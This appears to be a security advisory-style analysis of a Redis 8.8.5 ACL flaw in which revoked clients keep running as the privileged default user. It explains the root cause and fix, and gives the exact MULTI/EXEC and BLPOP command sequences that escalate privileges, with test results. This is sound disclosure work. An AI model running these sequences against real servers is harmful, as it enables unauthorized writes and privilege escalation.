# Analysis — Redis ACL post-revocation privilege escalation

* **Product**: Redis Open Source (`redis/redis`)
* **Vulnerable**: 8.8.5 (`c3322e799c581a17d4a66420462f22e4aa27dd89`)
* **Fixed**: 8.8.6 (`2c30c4009b0ff2aa7f848e420508f80769d37881`)
* **Class**: authentication/authorization bypass after credential revocation
  (`auth_bypass`), privilege escalation to the `default` ACL user
* **CVE**: none (stealth fix, Redis 8.8.6 security release, 2026-12-08)
* **Impact of the demonstrated primitive**: a user with no key patterns and no
  `+set` writes an arbitrary key as `default`; a revoked blocked client still
  consumes pushed data. No code execution was attempted or demonstrated.

## Root cause

### Revocation is not synchronous

`ACL DELUSER` removes the user from the `Users` radix tree and calls
`ACLFreeUserAndKillClients()` (`src/acl.c`), which walks `server.clients` and
calls `deauthenticateAndCloseClient()` for every client bound to that user
(`src/networking.c`):

```c
/* 8.8.5 */
void deauthenticateAndCloseClient(client *c) {
    c->user = DefaultUser;
    c->authenticated = 0;
    /* We will write replies to this client later, so we can't
     * close it directly even if async. */
    if (c == server.current_client) {
        c->flags |= CLIENT_CLOSE_AFTER_COMMAND;
    } else {
        freeClientAsync(c);
    }
}
```

Two properties turn this into an escalation:

1. **`DefaultUser` is fully privileged and, on a stock server, passwordless.**
   `ACLCreateDefaultUser()` builds it as `+@all ~* &* on nopass`
   (`src/acl.c`). `authRequired()` (`src/networking.c`) returns false whenever
   `default` is `nopass` and enabled, so `c->authenticated = 0` does not by
   itself stop the client.
2. **The client keeps running.** The *current* client (the one executing
   `EXEC`, which contains the self-`DELUSER`) is only flagged
   `CLIENT_CLOSE_AFTER_COMMAND`; `execCommand()` keeps iterating the queued
   commands. Other clients of the deleted user stay alive until
   `freeClientsInAsyncFreeQueue()` runs in `beforeSleep()`, after
   `handleClientsBlockedOnKeys()`.

`execCommand()` (`src/multi.c`) re-checks ACLs at execution time with
`ACLCheckAllPerm(c, ...)`, which reads `c->user` — now `DefaultUser`, so the
remaining queued commands are validated against full permissions. Lua
`redis.call()` inherits the calling client's user, so an `EVAL` queued by a user
without `+set` and without key patterns writes anything it wants.

The blocked-command path is the same substitution: the waiter is woken and
served while `c->user == DefaultUser`, before the async free. The reply is then
dropped when the client is freed, so the data is consumed and lost, not
exfiltrated.

### Why the queue-time ACL check does not stop it

Redis checks ACLs both when a command is queued and when `EXEC` runs it. The
queued `EVAL` must therefore declare **zero keys** (`EVAL <script> 0`); with a
declared key the queue-time key check fails and the transaction is aborted with
`EXECABORT`. The script itself names the key, so the write only happens if the
*execution-time* user is allowed to run `SET` on it — exactly the check the fix
changes.

## Fix (8.8.6)

The fix commit is *"Don't run queued commands as the default user after the
current user is deleted"* (`71c5d94614a894394f56c9683ddb160dbf183019`,
backported as 8.8.6):

* new `UnprivUser`: `ACLCreateUnlinkedUser()` (created then removed from the
  `Users` radix tree, so it cannot be found by name or used to `AUTH`) renamed
  to `(unpriv)` and left with no permissions and no keys;
* `ACLInit()` creates it once; `deauthenticateAndCloseClient()` switches
  revoked clients to `UnprivUser` instead of `DefaultUser`;
* `ACLLoadFromFile()` skips `clientIsUnpriv(c)` clients when re-binding names,
  so `ACL LOAD` cannot match the placeholder by name;
* `RM_GetClientUserNameById()` returns `NULL`/`EACCES` and
  `RM_GetCurrentUserName()` returns `NULL` for `(unpriv)` clients, so a module
  cannot turn the placeholder name into a lookup.

The queued `EVAL` now fails the execution-time check with `NOPERM`, and the
denial is recorded in `ACL LOG` with `username=(unpriv)`.

## Trigger used by this PoC

Both shapes from the release note, against the stock configuration (no
`aclfile`, `default` = `on nopass ~* &* +@all`):

1. **MULTI/EXEC self-revoke**

   ```text
   ACL SETUSER attacker reset on nopass +multi +exec +acl +eval   (admin)
   AUTH attacker ""
   SET secret pwned                -> NOPERM (probe: the user has no keys/+set)
   EVAL "return redis.call('SET','secret','pwned')" 0 -> NOPERM in script (probe)
   MULTI
   ACL DELUSER attacker            -> QUEUED
   EVAL "return redis.call('SET','secret','pwned')" 0 -> QUEUED
   EXEC
   ```

   * 8.8.5: EXEC switches the client to `DefaultUser`; the queued `EVAL` runs,
     `GET secret` on a second connection returns `pwned`, no ACL log entry. The
     revoked client itself only sees a closed connection (the reply is
     discarded), but the write is persisted.
   * 8.8.6: the queued `EVAL` is denied against `(unpriv)`, `secret` stays nil,
     and `ACL LOG` shows `username=(unpriv) object=eval context=multi
     reason=command`.

2. **Blocked client served after revocation**

   ```text
   ACL SETUSER popper reset on nopass +blpop ~mylist   (admin)
   AUTH popper "" ; BLPOP mylist 0                      (blocks)
   MULTI ; ACL DELUSER popper ; RPUSH mylist a ; EXEC   (admin)
   ```

   * 8.8.5: the woken `BLPOP` is served as `default`; `LRANGE mylist 0 -1` is
     empty and the revoked client's reply is lost.
   * 8.8.6: the woken command is checked against `(unpriv)`; `mylist` still
     holds `a`.

## Observed delta (normalized, identical across repeated runs)

| observation | 8.8.5 | 8.8.6 |
|---|---|---|
| `multi_probe_set` / `multi_probe_eval` | DENIED | DENIED |
| `multi_queued_deluser` / `multi_queued_eval` | QUEUED | QUEUED |
| `multi_exec_reply` | `io-error` (client closed) | `io-error` (client closed) |
| `multi_secret` after EXEC | `pwned` | `nil` |
| `multi_acl_log_count` | `0` | `1` |
| `multi_acl_log_username` | — | `(unpriv)` |
| `multi_acl_log_object` / `context` / `reason` | — | `eval` / `multi` / `command` |
| `blocked_list` after DELUSER+RPUSH | `[]` | `["a"]` |

`result.json` carries all raw observations plus `evidence_digest`
(sha256 over the normalized vulnerable/fixed maps) so a re-run can be compared
without timestamps.

## Reachability and preconditions

* The attacker needs a connection authenticated as the user that gets deleted.
  For the self-revoke shape the user must be allowed `+multi +exec +acl +eval`
  (a plausible grant where tenants run Lua and manage their own account); it
  needs **no** key patterns and **no** `+set`.
* Alternatively any principal that deletes another user (`ACL DELUSER`,
  `ACL LOAD`, narrower `ACL SETUSER` channel rules, module revocation) does not
  revoke that user's in-flight transaction or blocked command immediately.
  This defeats the purpose of revoking a compromised session.
* Stock `default` (`on nopass ~* +@all`) is the exploited fallback user.
  The upstream commit notes the queued-command variant also worked when
  `default` has a password; this PoC only exercises the stock, passwordless
  case.
* With `default` fully privileged, the same primitive can reach `CONFIG SET`,
  `ACL SETUSER` and `MODULE LOAD`. That full takeover is *not* demonstrated
  here and no RCE is claimed.

## Caveats

* Only the 8.8 branch pair is built and exercised. The same commit was
  cherry-picked to 8.12.2 / 8.10.5 / 8.8.6 and the feed lists simultaneous
  8.2.13 / 8.4.10 / 8.6.10 releases; those pairs were not built here.
* Not exercised: `ACL LOAD` removal, Pub/Sub permission narrowing, and the
  module API (`RM_GetCurrentUserName`) path. The patch includes the upstream
  regression tests for those.
* The transaction's side effects are observable even though the revoked client
  is closed before it receives the reply; the PoC therefore asserts on server
  state and `ACL LOG`, not on the client's reply.
* The exploit depends on the event-loop ordering (queued work and woken
  blocked clients run before the async free). It is deterministic on the
  pinned build: repeated `verify.sh` runs produce an identical evidence digest.
